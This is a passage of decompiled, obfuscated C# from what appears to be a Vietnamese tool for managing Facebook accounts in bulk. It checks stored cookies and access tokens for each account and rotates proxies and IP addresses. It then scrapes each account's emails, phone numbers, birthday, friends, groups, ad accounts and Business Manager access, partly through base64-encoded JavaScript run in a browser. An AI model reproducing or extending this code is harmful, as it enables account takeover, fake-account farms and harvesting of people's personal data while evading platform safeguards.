						else
						{
							Application.DoEvents();
							Thread.Sleep(200);
						}
					}
					else
					{
						num++;
					}
				}
				goto default;
			}
			default:
				{
					int tickCount = Environment.TickCount;
					while (int_4 > 0 && Environment.TickCount - tickCount <= 60000)
					{
						GClass6.smethod_47(1.0);
					}
					break;
				}
				IL_036c:
				GClass24.A83252B5("Không thê\u0309 đô\u0309i ip!", 3);
				break;
				IL_05e7:
				GClass24.A83252B5("Không thê\u0309 đô\u0309i ip!", 3);
				break;
			}
			method_105("stop");
			if (bool_0)
			{
				GClass24.A83252B5("Token trung gian die!");
			}
			if (C5B7B40F)
			{
				GClass24.A83252B5("Cookie trung gian die!");
			}
		}).Start();
	}

	private bool D9ABA3AA(int int_3, string string_2, string CB3FD006, bool bool_6)
	{
		try
		{
			string text = method_132(int_3, "cId");
			string text2 = method_132(int_3, "cUid");
			string string_3 = method_132(int_3, "cUseragent").Trim();
			var (string_4, num) = method_110(int_3);
			if (bool_6)
			{
				string_3 = "";
				string_4 = "";
				num = 0;
			}
			string text3 = "";
			string text4 = "";
			if (text2 == "")
			{
				text4 = GClass18.EB2AF72C("Không co\u0301 uid!");
			}
			else
			{
				string text5 = ADBF772A.smethod_11(string_2, CB3FD006, text2, string_3, string_4, num);
				if (text5 == "-1")
				{
					method_123(int_3, GClass18.EB2AF72C("Không check đươ\u0323c!"));
					return false;
				}
				string[] array = text5.Split('|');
				if (Convert.ToBoolean(array[0]))
				{
					text3 = "Live";
					C68154AC.AA08090C(text, "name|gender|birthday|friends|groups" + ((array[5] != "") ? "|email" : ""), array[1] + "|" + array[2] + "|" + array[3] + "|" + array[6] + "|" + array[7] + ((array[5] != "") ? ("|" + array[5]) : ""));
					method_127(int_3, "cName", array[1]);
					method_127(int_3, "cGender", array[2]);
					method_127(int_3, "cBirthday", array[3]);
					if (array[5] != "")
					{
						method_127(int_3, "cEmail", array[5]);
					}
					method_127(int_3, "cFriend", array[6]);
					method_127(int_3, "cGroup", array[7]);
					text4 = "Câ\u0323p nhâ\u0323t thông tin tha\u0300nh công!";
				}
				else
				{
					text3 = "Die";
					text4 = GClass18.EB2AF72C("Tài khoản die!");
				}
			}
			method_123(int_3, text4);
			if (text3 != "")
			{
				method_124(int_3, text3);
			}
		}
		catch
		{
			method_123(int_3, GClass18.EB2AF72C("Không check đươ\u0323c!"));
		}
		return true;
	}

	private void EDB77300(int int_3)
	{
		try
		{
			string text = method_132(int_3, "cId");
			string text2 = method_132(int_3, "cCookies");
			method_132(int_3, "cToken");
			string text3 = method_132(int_3, "cUseragent").Trim();
			(string proxy, int typeProxy) tuple = method_110(int_3);
			string item = tuple.proxy;
			int item2 = tuple.typeProxy;
			string text4 = "";
			string text5 = "";
			if (text2 == "")
			{
				text4 = GClass18.EB2AF72C("Cookie trô\u0301ng");
			}
			else
			{
				string text6 = ADBF772A.smethod_13(text2, text3, item, item2);
				if (text6 == "-1")
				{
					text4 = "Cookie die";
				}
				else
				{
					string[] array = text6.Split('|');
					if (Convert.ToBoolean(array[0]))
					{
						text5 = "Live";
						C68154AC.AA08090C(text, "name|gender|birthday|friends|groups" + ((array[5] != "") ? "|email" : ""), array[1] + "|" + array[2] + "|" + array[3] + "|" + array[6] + "|" + array[7] + ((array[5] != "") ? ("|" + array[5]) : ""));
						method_127(int_3, "cName", array[1]);
						method_127(int_3, "cGender", array[2]);
						method_127(int_3, "cBirthday", array[3]);
						if (array[5] != "")
						{
							method_127(int_3, "cEmail", array[5]);
						}
						method_127(int_3, "cFriend", array[6]);
						method_127(int_3, "cGroup", array[7]);
						text4 = GClass18.EB2AF72C("Câ\u0323p nhâ\u0323t thông tin tha\u0300nh công!");
					}
					else
					{
						text5 = "Die";
						text4 = GClass18.EB2AF72C("Tài khoản die!");
					}
				}
			}
			method_123(int_3, text4);
			if (text5 != "")
			{
				method_124(int_3, text5);
			}
		}
		catch
		{
			method_123(int_3, GClass18.EB2AF72C("Không check đươ\u0323c!"));
		}
	}

	private bool method_116(int int_3, string string_2)
	{
		try
		{
			string f = method_132(int_3, "cId");
			string text = method_132(int_3, "cUid");
			string text2 = "";
			string text3 = ADBF772A.D9B63A91(text, string_2);
			if (text3 == "-1")
			{
				method_123(int_3, GClass18.EB2AF72C("Không check đươ\u0323c!"));
				return false;
			}
			string[] array = text3.Split('|');
			if (Convert.ToBoolean(array[0]))
			{
				C68154AC.AA08090C(f, "name|gender", array[1] + "|" + array[2]);
				method_127(int_3, "cName", array[1]);
				method_127(int_3, "cGender", array[2]);
				if (array[6] != "")
				{
					method_127(int_3, "cFriend", array[6]);
					C68154AC.smethod_9(f, "friends", array[6]);
				}
				if (array[7] != "")
				{
					method_127(int_3, "cGroup", array[7]);
					C68154AC.smethod_9(f, "groups", array[7]);
				}
				method_124(int_3, "Live");
				text2 = GClass18.EB2AF72C("Câ\u0323p nhâ\u0323t thông tin tha\u0300nh công!");
			}
			else
			{
				method_124(int_3, "Die");
				text2 = GClass18.EB2AF72C("Tài khoản Die!");
			}
			method_123(int_3, text2);
		}
		catch
		{
			method_123(int_3, GClass18.EB2AF72C("Không check đươ\u0323c!"));
		}
		return true;
	}

	private void D421FB29(A00DA00E a00DA00E_0, int int_3)
	{
		try
		{
			a00DA00E_0.B33FF529("vi_VN");
			a00DA00E_0.method_14("https://m.facebook.com/account_status");
			string text = a00DA00E_0.method_16("return document.querySelector('[data-nt=\"NT:DECOR\"]').innerText.split('\\n').filter(e => e.includes('không thể'))[0]??''").ToString();
			if (text != "")
			{
				A5325FBA(int_3, "cGhiChu", "(" + DateTime.Now.ToString("dd/MM/yyyy HH:mm:ss") + ") " + text, "ghiChu");
			}
		}
		catch (Exception)
		{
		}
	}

	private void method_117(A00DA00E BD8E7E81, int int_3, string string_2, int int_4)
	{
		try
		{
			string text = BD8E7E81.method_36();
			string text2 = "";
			string text3 = "";
			string text4 = "";
			string text5 = "";
			string text6 = "";
			string text7 = "";
			string text8 = "";
			string text9 = "";
			string text10 = "";
			string text11 = "";
			string text12 = "";
			string text13 = "";
			string text14 = "";
			string text15 = "";
			string text16 = "";
			string text17 = "";
			string text18 = "";
			if (!GClass21.smethod_0("configInteractGeneral").method_5("ckbName"))
			{
				text2 = "-";
			}
			if (!GClass21.smethod_0("configInteractGeneral").method_5("ckbGender"))
			{
				text5 = "-";
			}
			if (!GClass21.smethod_0("configInteractGeneral").method_5("ckbBirthday"))
			{
				text9 = "-";
			}
			if (!GClass21.smethod_0("configInteractGeneral").method_5("ckbNgayTao"))
			{
				text13 = "-";
			}
			if (!GClass21.smethod_0("configInteractGeneral").method_5("ckbEmail"))
			{
				text12 = "-";
			}
			if (!GClass21.smethod_0("configInteractGeneral").method_5("ckbFriend"))
			{
				text3 = "-";
			}
			if (!GClass21.smethod_0("configInteractGeneral").method_5("ckbGroup"))
			{
				text6 = "-";
			}
			if (!GClass21.smethod_0("configInteractGeneral").method_5("ckbPagePro5"))
			{
				text4 = "-";
			}
			if (!GClass21.smethod_0("configInteractGeneral").method_5("ckbFollow"))
			{
				text10 = "-";
			}
			if (!GClass21.smethod_0("configInteractGeneral").method_5("ckbPhone"))
			{
				text14 = "-";
			}
			if (!GClass21.smethod_0("configInteractGeneral").method_5("ckbHometown"))
			{
				text7 = "-";
			}
			if (!GClass21.smethod_0("configInteractGeneral").method_5("ckbLocation"))
			{
				text8 = "-";
			}
			if (!GClass21.smethod_0("configInteractGeneral").method_5("ckbAvatar"))
			{
				text16 = "-";
			}
			if (!GClass21.smethod_0("configInteractGeneral").method_5("ckbDating"))
			{
				text11 = "-";
			}
			if (!GClass21.smethod_0("configInteractGeneral").method_5("ckbAds"))
			{
				text15 = "-";
			}
			if (!GClass21.smethod_0("configInteractGeneral").method_5("ckbBM"))
			{
				text17 = "-";
			}
			if (!GClass21.smethod_0("configInteractGeneral").method_5("ckbFbBlock"))
			{
				text18 = "-";
			}
			string text19 = "";
			if (text16 == "")
			{
				string text20 = ADBF772A.E19745A2(text, string_2, int_4);
				if (text20 == "0")
				{
					text16 = "No";
				}
				else if (text20 == "1")
				{
					text16 = "Yes";
				}
				A5325FBA(int_3, "cAvatar", text16, "avatar", bool_6: false);
			}
			if (text2 == "" || text3 == "" || text13 == "")
			{
				string text21 = ADBF772A.smethod_6(text, string_2, int_4);
				if (text21.StartsWith("1|"))
				{
					string[] array = text21.Split('|');
					if (text2 == "")
					{
						text2 = array[1];
						A5325FBA(int_3, "cName", text2, "name", bool_6: false);
					}
					if (text3 == "")
					{
						text3 = array[2];
						if (text3 == "0")
						{
							text3 = "";
						}
						A5325FBA(int_3, "cFriend", text3, "friends", bool_6: false);
					}
					if (text13 == "")
					{
						text13 = array[3];
						A5325FBA(int_3, "cDateCreateAcc", text13, "dateCreateAcc", bool_6: false);
					}
				}
			}
			if (text3 == "" || text2 == "" || text5 == "" || text9 == "")
			{
				string input = BD8E7E81.method_46("https://www.facebook.com/profile.php?id=" + BD8E7E81.D21BA33B + "&sk=about_contact_and_basic_info");
				text3 = Regex.Match(input, "\"id\":\"" + GClass6.smethod_43("app_collection:" + BD8E7E81.D21BA33B + ":2356318349:2") + "\",\"items\":{\"count\":(\\d+)}").Groups[1].Value;
				A5325FBA(int_3, "cFriend", text3, "friends", bool_6: false);
				Match match = Regex.Match(input, "\"data\":{\"name\":\"(.*?)\",\"gender\":\"(.*?)\"");
				if (match.Success)
				{
					text2 = Regex.Unescape(match.Groups[1].Value);
					A5325FBA(int_3, "cName", text2, "name", bool_6: false);
					text5 = match.Groups[2].Value.ToLower();
					A5325FBA(int_3, "cGender", text5, "gender", bool_6: false);
				}
				match = Regex.Match(input, "\"day\":(\\d+),\"month\":(\\d+),\"year\":(\\d+),");
				if (match.Success)
				{
					try
					{
						text9 = match.Groups[2].Value + "/" + match.Groups[1].Value + "/" + match.Groups[3].Value;
						A5325FBA(int_3, "cBirthday", text9, "birthday", bool_6: false);
					}
					catch (Exception)
					{
					}
				}
			}
			if (text19 == "")
			{
				text19 = BD8E7E81.method_37();
			}
			string text22 = "av=" + BD8E7E81.D21BA33B + "&__user=" + BD8E7E81.D21BA33B + "&__a=1&__dyn=&__csr=&__req=&__hs=&dpr=&__ccg=&__rev=&__s=&__hsi=&__comet_req=15&fb_dtsg=" + text19 + "&jazoest=25389&lsd=dXx0C5PYe6DF2HH9mgHWfS&__spin_r=&__spin_b=&__spin_t=&fb_api_caller_class=RelayModern&";
			if (text6 == "")
			{
				string aEBFB3A = (text22 += "variables={\"ordering\":[\"integrity_signals\"],\"scale\":1}&doc_id=6985470494844388");
				string json = BD8E7E81.E2081328("https://www.facebook.com/api/graphql", aEBFB3A);
				try
				{
					text6 = JObject.Parse(json)["data"]!["viewer"]!["all_joined_groups"]!["total_joined_groups"]!.ToString();
					A5325FBA(int_3, "cGroup", text6, "groups", bool_6: false);
				}
				catch (Exception)
				{
				}
			}
			if (text13 == "")
			{
				string aEBFB3A2 = (text22 = text22 + "&variables={\"actionBarRenderLocation\":\"WWW_COMET_HOVERCARD\",\"context\":\"MARKETPLACE\",\"entityID\":\"" + BD8E7E81.D21BA33B + "\",\"includeTdaInfo\":false,\"scale\":1.5,\"__relay_internal__pv__VideoPlayerRelayReplaceDashManifestWithPlaylistrelayprovider\":false}&doc_id=7863557980324041&locale=en_US");
				string json2 = BD8E7E81.E2081328("https://www.facebook.com/api/graphql", aEBFB3A2);
				try
				{
					text13 = JObject.Parse(json2)["data"]!["node"]!["comet_hovercard_renderer"]!["user"]!["join_time"]!.ToString();
					if (text13 != "")
					{
						text13 = GClass6.EF9AA63E(Convert.ToDouble(text13)).ToString("dd/MM/yyyy HH:mm:ss");
						A5325FBA(int_3, "cDateCreateAcc", text13, "dateCreateAcc", bool_6: false);
					}
				}
				catch (Exception)
				{
				}
			}
			if (text10 == "")
			{
				string input2 = BD8E7E81.method_46("https://www.facebook.com/" + BD8E7E81.D21BA33B);
				text10 = Regex.Match(input2, "followers\" role=\"link\" tabindex=\"0\">(\\d+) ").Groups[1].Value;
				A5325FBA(int_3, "cFollow", text10, "follow", bool_6: false);
			}
			if (text6 == "" || text7 == "" || text8 == "" || text11 == "" || text12 == "" || text4 == "" || text13 == "" || text14 == "")
			{
				if (!BD8E7E81.method_13().StartsWith("https://www.facebook.com/") || BD8E7E81.method_13().StartsWith("https://www.facebook.com/api/graphql"))
				{
					BD8E7E81.method_14("https://www.facebook.com/");
				}
				if (text12 == "")
				{
					text12 = string.Join(", ", BD8E7E81.method_61());
					if (text12 != "")
					{
						A5325FBA(int_3, "cEmail2", $"{text12.Split(',').Length} ({text12})", "email2");
					}
					else
					{
						A5325FBA(int_3, "cEmail2", "0", "email2");
					}
					if (method_132(int_3, "cEmail") == "")
					{
						A5325FBA(int_3, "cEmail", text12.Split(',')[0], "email", bool_6: false);
					}
				}
				if (text14 == "")
				{
					text14 = string.Join(", ", BD8E7E81.method_60());
					if (text14 != "")
					{
						A5325FBA(int_3, "cPhone", $"{text14.Split(',').Length} ({text14})", "phone");
					}
					else
					{
						A5325FBA(int_3, "cPhone", "0", "phone");
					}
				}
				if (text6 == "")
				{
					if (text19 == "")
					{
						text19 = BD8E7E81.method_37();
					}
					text6 = BD8E7E81.method_62(text19);
					A5325FBA(int_3, "cGroup", text6, "groups", bool_6: false);
				}
				if (text13 == "")
				{
					try
					{
						text13 = BD8E7E81.EC39B39B("GetNgayTaoWWW");
						A5325FBA(int_3, "cDateCreateAcc", text13, "dateCreateAcc", bool_6: false);
					}
					catch
					{
					}
				}
				if (text11 == "")
				{
					text11 = BD8E7E81.method_65();
					A5325FBA(int_3, "cDating", text11, "dating", bool_6: false);
				}
				if (text8 == "")
				{
					BD8E7E81.B33FF529();
					text8 = BD8E7E81.E93646A3();
					A5325FBA(int_3, "cLocation", text8, "location", bool_6: false);
				}
				if (text4 == "")
				{
					text4 = BD8E7E81.E00AC1A2().Count.ToString();
					A5325FBA(int_3, "cPagePro5", text4, "pagePro5", bool_6: false);
				}
				if (text7 == "")
				{
					BD8E7E81.B33FF529();
					text7 = BD8E7E81.method_66();
					A5325FBA(int_3, "cHometown", text7.Split('|')[0], "hometown", bool_6: false);
					A5325FBA(int_3, "cCurrentCity", text7.Split('|')[1], "currentCity", bool_6: false);
				}
			}
			if (text14 == "" || text9 == "" || text5 == "")
			{
				if (!BD8E7E81.method_13().StartsWith("https://mbasic.facebook.com/"))
				{
					BD8E7E81.method_14("https://mbasic.facebook.com/");
				}
				if (BD8E7E81.C3250D05() == 3)
				{
					if (text14 == "")
					{
						List<string> list = BD8E7E81.method_60();
						if (list.Count == 0)
						{
							A5325FBA(int_3, "cPhone", "0", "phone");
						}
						else
						{
							A5325FBA(int_3, "cPhone", string.Format("{0} ({1})", list.Count, string.Join(", ", list)), "phone");
						}
					}
					if (text9 == "" || text5 == "")
					{
						string text23 = BD8E7E81.method_16(GClass6.A9AC3093("YXN5bmMgZnVuY3Rpb24gUmVxdWVzdEdldCh1cmwpIHsKICAgIHZhciBvdXRwdXQgPSAnJzsKICAgIHRyeSB7CiAgICAgICAgdmFyIHJlc3BvbnNlID0gYXdhaXQgZmV0Y2godXJsKTsKICAgICAgICBpZiAocmVzcG9uc2Uub2spIHsKICAgICAgICAgICAgdmFyIGJvZHkgPSBhd2FpdCByZXNwb25zZS50ZXh0KCk7CiAgICAgICAgICAgIHJldHVybiBib2R5OwogICAgICAgIH0KICAgIH0gY2F0Y2ggeyB9CiAgICByZXR1cm4gb3V0cHV0Owp9OwoKdmFyIGh0bWwgPSBhd2FpdCBSZXF1ZXN0R2V0KCdodHRwczovL21iYXNpYy5mYWNlYm9vay5jb20vcHJvZmlsZS9lZGl0L2luZm90YWIvc2VjdGlvbi9mb3Jtcy8/c2VjdGlvbj1iYXNpYy1pbmZvJyk7Cmh0bWwgPSB1bmVzY2FwZShodG1sKS5yZXBsYWNlKC8mYW1wOy9nLCAnJicpCgp2YXIgZWwgPSBkb2N1bWVudC5jcmVhdGVFbGVtZW50KCdodG1sJyk7CmVsLmlubmVySFRNTCA9IGh0bWw7Cgp2YXIgYmlydGhkYXkgPSBlbC5xdWVyeVNlbGVjdG9yKCdbbmFtZT0iYmlydGhkYXlfbW9udGgiXT5vcHRpb25bc2VsZWN0ZWQ9IjEiXScpLnZhbHVlICsgJy8nICsgZWwucXVlcnlTZWxlY3RvcignW25hbWU9ImJpcnRoZGF5X2RheSJdPm9wdGlvbltzZWxlY3RlZD0iMSJdJykudmFsdWUgKyAnLycgKwplbC5xdWVyeVNlbGVjdG9yKCdbbmFtZT0iYmlydGhkYXlfeWVhciJdPm9wdGlvbltzZWxlY3RlZD0iMSJdJykudmFsdWU7CnZhciBnZW5kZXIgPSBlbC5xdWVyeVNlbGVjdG9yKCdpbnB1dFtjaGVja2VkPSIxIl1bbmFtZT0iZ2VuZGVyIl0nKS52YWx1ZT09MT8nZmVtYWxlJzonbWFsZSc7CnJldHVybiBiaXJ0aGRheSsnfCcrZ2VuZGVyOw==")).ToString();
						if (text23.Split('|').Length > 1)
						{
							if (text9 == "")
							{
								text9 = text23.Split('|')[0];
								A5325FBA(int_3, "cBirthday", text9, "birthday", bool_6: false);
							}
							if (text5 == "")
							{
								text5 = text23.Split('|')[1];
								A5325FBA(int_3, "cGender", text5, "gender", bool_6: false);
							}
						}
					}
				}
			}
			if (text2 == "" || text12 == "" || text10 == "" || text3 == "" || text18 == "" || text13 == "")
			{
				if (!BD8E7E81.method_13().StartsWith("https://mobile.facebook.com/"))
				{
					BD8E7E81.method_14("https://mobile.facebook.com/");
				}
				if (BD8E7E81.C3250D05() == 2)
				{
					if (text19 == "")
					{
						text19 = BD8E7E81.method_37();
					}
					if (text2 == "" || text12 == "")
					{
						string text24 = BD8E7E81.method_16(GClass6.A9AC3093("YXN5bmMgZnVuY3Rpb24gUmVxdWVzdEdldCh1cmwpIHsKICAgIHZhciBvdXRwdXQgPSAnJzsKICAgIHRyeSB7CiAgICAgICAgdmFyIHJlc3BvbnNlID0gYXdhaXQgZmV0Y2godXJsKTsKICAgICAgICBpZiAocmVzcG9uc2Uub2spIHsKICAgICAgICAgICAgdmFyIGJvZHkgPSBhd2FpdCByZXNwb25zZS50ZXh0KCk7CiAgICAgICAgICAgIHJldHVybiBib2R5OwogICAgICAgIH0KICAgIH0gY2F0Y2ggeyB9CiAgICByZXR1cm4gb3V0cHV0Owp9OwoKdmFyIGh0bWwgPSBhd2FpdCBSZXF1ZXN0R2V0KCdodHRwczovL21vYmlsZS5mYWNlYm9vay5jb20vcHJvZmlsZS5waHA/dj1pbmZvJyk7Cmh0bWwgPSB1bmVzY2FwZShodG1sKS5yZXBsYWNlKC8mYW1wOy9nLCAnJicpCgp2YXIgZWwgPSBkb2N1bWVudC5jcmVhdGVFbGVtZW50KCdodG1sJyk7CmVsLmlubmVySFRNTCA9IGh0bWw7Cgp2YXIgbmFtZSA9IGVsLnF1ZXJ5U2VsZWN0b3IoJ3RpdGxlJykuaW5uZXJUZXh0OwppZiAobmFtZSA9PT0gJ0ZhY2Vib29rJykgewogICAgdmFyIGNoZWNrID0gaHRtbC5tYXRjaChuZXcgUmVnRXhwKCciTkFNRSI6IiguKj8pIicpKSA/PyAnJwogICAgaWYgKGNoZWNrICE9PSAnJykKICAgICAgICBuYW1lID0gSlNPTi5wYXJzZSgnIicgKyBjaGVja1sxXSArICciJyk7Cn0KCnZhciBlbWFpbD1bXTsgCmVsLnF1ZXJ5U2VsZWN0b3JBbGwoJ1tocmVmKj0ibWFpbHRvOiJdJykuZm9yRWFjaChlID0+IGVtYWlsLnB1c2goZS5pbm5lclRleHQpKTsKcmV0dXJuIG5hbWUrJ3wnK2VtYWlsLmpvaW4oJywgJyk7")).ToString();
						if (text24.Split('|').Length > 1)
						{
							if (text12 == "")
							{
								text12 = text24.Split('|')[1].Trim();
								if (text12 != "")
								{
									A5325FBA(int_3, "cEmail2", $"{text12.Split(',').Length} ({text12})", "email2");
									if (method_132(int_3, "cEmail") == "")
									{
										A5325FBA(int_3, "cEmail", text12.Split(',')[0], "email", bool_6: false);
									}
								}
								else
								{
									A5325FBA(int_3, "cEmail2", "0", "email2");
								}
							}
							if (text2 == "")
							{
								text2 = text24.Split('|')[0];
								A5325FBA(int_3, "cName", text2, "name", bool_6: false);
							}
						}
					}
					if (text10 == "")
					{
						text10 = BD8E7E81.method_16(GClass6.A9AC3093("YXN5bmMgZnVuY3Rpb24gUmVxdWVzdEdldCh1cmwpIHsKICAgIHZhciBvdXRwdXQgPSAnJzsKICAgIHRyeSB7CiAgICAgICAgdmFyIHJlc3BvbnNlID0gYXdhaXQgZmV0Y2godXJsKTsKICAgICAgICBpZiAocmVzcG9uc2Uub2spIHsKICAgICAgICAgICAgdmFyIGJvZHkgPSBhd2FpdCByZXNwb25zZS50ZXh0KCk7CiAgICAgICAgICAgIHJldHVybiBib2R5OwogICAgICAgIH0KICAgIH0gY2F0Y2ggeyB9CiAgICByZXR1cm4gb3V0cHV0Owp9OwoKdmFyIGh0bWwgPSBhd2FpdCBSZXF1ZXN0R2V0KCdodHRwczovL21vYmlsZS5mYWNlYm9vay5jb20vbWU/dj1mb2xsb3dlcnMnKTsKaHRtbCA9IHVuZXNjYXBlKGh0bWwpLnJlcGxhY2UoLyZhbXA7L2csICcmJykKCnZhciBlbCA9IGRvY3VtZW50LmNyZWF0ZUVsZW1lbnQoJ2h0bWwnKTsKZWwuaW5uZXJIVE1MID0gaHRtbDsKCnZhciBmb2xsb3cgPSBlbC5xdWVyeVNlbGVjdG9yKCdbZGF0YS1zaWdpbD0icHJvZmlsZS1jYXJkLWhlYWRlciJdIHNwYW4nKS5pbm5lclRleHQucmVwbGFjZUFsbCgnLicsJycpLnJlcGxhY2VBbGwoJywnLCcnKTsKcmV0dXJuIGZvbGxvdzs=")).ToString();
						A5325FBA(int_3, "cFollow", text10, "follow", bool_6: false);
					}
					if (text3 == "")
					{
						text3 = BD8E7E81.method_16(GClass6.A9AC3093("YXN5bmMgZnVuY3Rpb24gUmVxdWVzdEdldCh1cmwpIHsKICAgIHZhciBvdXRwdXQgPSAnJzsKICAgIHRyeSB7CiAgICAgICAgdmFyIHJlc3BvbnNlID0gYXdhaXQgZmV0Y2godXJsKTsKICAgICAgICBpZiAocmVzcG9uc2Uub2spIHsKICAgICAgICAgICAgdmFyIGJvZHkgPSBhd2FpdCByZXNwb25zZS50ZXh0KCk7CiAgICAgICAgICAgIHJldHVybiBib2R5OwogICAgICAgIH0KICAgIH0gY2F0Y2ggeyB9CiAgICByZXR1cm4gb3V0cHV0Owp9OwoKdmFyIGh0bWwgPSBhd2FpdCBSZXF1ZXN0R2V0KCdodHRwczovL21vYmlsZS5mYWNlYm9vay5jb20vZnJpZW5kcy9jZW50ZXIvZnJpZW5kcy8/bWZmX25hdj0xJyk7Cmh0bWwgPSB1bmVzY2FwZShodG1sKS5yZXBsYWNlKC8mYW1wOy9nLCAnJicpCgp2YXIgZWwgPSBkb2N1bWVudC5jcmVhdGVFbGVtZW50KCdodG1sJyk7CmVsLmlubmVySFRNTCA9IGh0bWw7Cgp2YXIgZnJpZW5kID0gZWwucXVlcnlTZWxlY3RvcignI2ZyaWVuZHNfY2VudGVyX21haW4gaGVhZGVyPmgzJykuaW5uZXJUZXh0LnJlcGxhY2VBbGwoJy4nLCcnKS5yZXBsYWNlQWxsKCcsJywnJyk7CnZhciBhcnIgPSBmcmllbmQuc3BsaXQoJyAnKTsKZm9yIChjb25zdCBzIG9mIGFycikgewogICAgdmFyIGNvdW50ID0gZnJpZW5kLm1hdGNoKG5ldyBSZWdFeHAoIlxcZCsiKSkgPz8gIiIKICAgIAogICAgaWYgKGNvdW50ICE9PSAiIikgewogICAgICAgcmV0dXJuIGNvdW50WzBdOwogICAgfQp9CnJldHVybiAiIjs=")).ToString();
						A5325FBA(int_3, "cFriend", text3, "friends", bool_6: false);
					}
					if (text13 == "")
					{
						string aEBFB3A3 = "av=" + text + "&__user=" + text + "&__a=1&__dyn=1KQdAGm1gxu4U4ifDg9ppkdwjEO3m2i5UfXwqobEdEc8uxa0CErx64o14Ue8hwem0iy1gCwSxu0BU3JxO1ZxObwro7ifw5KzHzo2XwgE7e2l0Fwwyo36w9y3S0H8-7E2swjomwci1qw8W1uwa6dx-220gO2S3qazo11E&__csr=&__req=1&__hs=18971.BP%3Amtouch_pkg.2.0.0.0.&dpr=1&__ccg=GOOD&__rev=1004845060&__s=do7c8y%3Aww1r8l%3A0v2z8s&__hsi=7040004543784139804-0&__comet_req=0&fb_dtsg=" + text19 + "&jazoest=22054&lsd=a6ZTh8EqdA92mjLKRptlTx&fb_api_caller_class=RelayModern&fb_api_req_friendly_name=MUserDataAccessHubListContainerQuery&variables=%7B%22logging_id%22%3A%22PERSONAL_INFO_GROUPING%22%7D&server_timestamps=true&doc_id=4080140792107320";
						string json3 = BD8E7E81.E2081328("https://mobile.facebook.com/api/graphql/", aEBFB3A3);
						try
						{
							JObject jObject = JObject.Parse(json3);
							text13 = jObject["data"]!["ayi_tile_action_list_page"]!["links"]![1]!["non_link_content"]!["metadata"]!.ToString();
							A5325FBA(int_3, "cDateCreateAcc", text13, "dateCreateAcc", bool_6: false);
						}
						catch
						{
						}
					}
					if (text18 == "")
					{
						BD8E7E81.B33FF529();
						string text25 = BD8E7E81.method_46("https://mobile.facebook.com/account_status/").ToLower();
						if (text25.Contains("Account restricted".ToLower()))
						{
							A5325FBA(int_3, "cFbBlock", "Account restricted", "fbBlock");
						}
						else
						{
							A5325FBA(int_3, "cFbBlock", "", "fbBlock");
						}
					}
				}
			}
			if (!(text3 == "") && !(text6 == "") && !(text4 == "") && !(text15 == "") && !(text17 == "") && !(text13 == ""))
			{
				return;
			}
			string text26 = BD8E7E81.method_76();
			if (text26 == "")
			{
				text26 = BD8E7E81.C1037035();
			}
			if (text26 == "")
			{
				return;
			}
			if (!BD8E7E81.method_13().StartsWith("https://graph.facebook.com/"))
			{
				BD8E7E81.method_14("https://graph.facebook.com/");
			}
			if (text3 == "" || text13 == "")
			{
				string text27 = BD8E7E81.method_63(text26);
				if (text27.Contains('|'))
				{
					if (text13 == "")
					{
						text13 = text27.Split('|')[0];
						text13 = GClass6.EF9AA63E(Convert.ToDouble(text13)).ToString("dd/MM/yyyy HH:mm:ss");
						A5325FBA(int_3, "cDateCreateAcc", text13, "dateCreateAcc", bool_6: false);
					}
					if (text3 == "")
					{
						text3 = text27.Split('|')[1];
						A5325FBA(int_3, "cFriend", text3, "friends", bool_6: false);
					}
				}
			}
			if (text3 == "" || text4 == "" || text15 == "")
			{
				string text28 = BD8E7E81.method_64(text26, text3, text4, text15);
				if (text28 != "")
				{
					try
					{
						JObject jObject2 = JObject.Parse(text28);
						if (text3 == "")
						{
							text3 = jObject2["friend"]!.ToString();
							A5325FBA(int_3, "cFriend", text3, "friends", bool_6: false);
						}
						if (text4 == "")
						{
							text4 = jObject2["page"]!.ToString();
							A5325FBA(int_3, "cPagePro5", text4, "pagePro5", bool_6: false);
						}
						if (text15 == "")
						{
							text15 = jObject2["ads"]!.ToString();
							A5325FBA(int_3, "cAds", text15.Replace("|", "*"), "ads", bool_6: false);
						}
					}
					catch (Exception)
					{
					}
				}
			}
			if (text6 == "")
			{
				text6 = BD8E7E81.D7ABCF30(text26);
				A5325FBA(int_3, "cGroup", text6, "groups", bool_6: false);
			}
			if (text17 == "")
			{
				text17 = BD8E7E81.AE21A89E(text26);
				A5325FBA(int_3, "cBM", text17, "bm", bool_6: false);
			}
		}
		catch
		{
		}
	}

	private void BF213A3C(int int_3)
	{
		try
		{
			string text = method_132(int_3, "cId");
			string text2 = method_132(int_3, "cToken");
			string text3 = method_132(int_3, "cCookies");
			string string_ = method_132(int_3, "cUseragent").Trim();
			(string proxy, int typeProxy) tuple = method_110(int_3);
			string item = tuple.proxy;
			int item2 = tuple.typeProxy;
			string text4 = "";
			string text5 = "";
			if (text2 == "")
			{
				text5 = GClass18.EB2AF72C("Token trô\u0301ng");
			}
			else
			{
				string text6 = ADBF772A.smethod_11(text3, text2, "", string_, item, item2);
				if (text6 == "-1")
				{
					text5 = "Token die";
				}
				else
				{
					string[] array = text6.Split('|');
					if (Convert.ToBoolean(array[0]))
					{
						text4 = "Live";
						C68154AC.AA08090C(text, "name|gender|birthday|friends|groups" + ((array[5] != "") ? "|email" : ""), array[1] + "|" + array[2] + "|" + array[3] + "|" + array[6] + "|" + array[7] + ((array[5] != "") ? ("|" + array[5]) : ""));
						method_127(int_3, "cName", array[1]);
						method_127(int_3, "cGender", array[2]);
						method_127(int_3, "cBirthday", array[3]);
						if (array[5] != "")
						{
							method_127(int_3, "cEmail", array[5]);
						}
						method_127(int_3, "cFriend", array[6]);
						method_127(int_3, "cGroup", array[7]);
					}
					else
					{
						text4 = "Die";
					}
					text5 = "Câ\u0323p nhâ\u0323t thông tin tha\u0300nh công!";
				}
			}
			method_123(int_3, text5);
			if (text4 != "")
			{
				method_124(int_3, text4);
			}
		}
		catch
		{
			method_123(int_3, "Không check đươ\u0323c!");
		}
	}

	private void FE8B1A85(object sender, DataGridViewSortCompareEventArgs e)
	{
		GClass22.A99DAB37(e);
	}

	private void AB3F03B7_Click(object sender, EventArgs e)
	{
		string text = GClass21.smethod_0("configDatagridview").method_10();
		GClass6.smethod_29(new fCauHinhHienThi());
		if (GClass21.smethod_0("configDatagridview").method_10() != text)
		{
			method_135();
		}
	}

	private void DD144D99(object sender, EventArgs e)
	{
		FF8E3214("Useragent");
	}

	private void A93DE407(object sender, EventArgs e)
	{
		int F22512AB = 0;
		int int_0 = GClass21.smethod_0("configGeneral").method_4("nudHideThread", 10);
		E638E032.smethod_4(E0B0C4B5: false);
		new Thread((ThreadStart)delegate
		{
			method_105("start");
			int num = 0;
			while (num < E2353C8F.Rows.Count)
			{
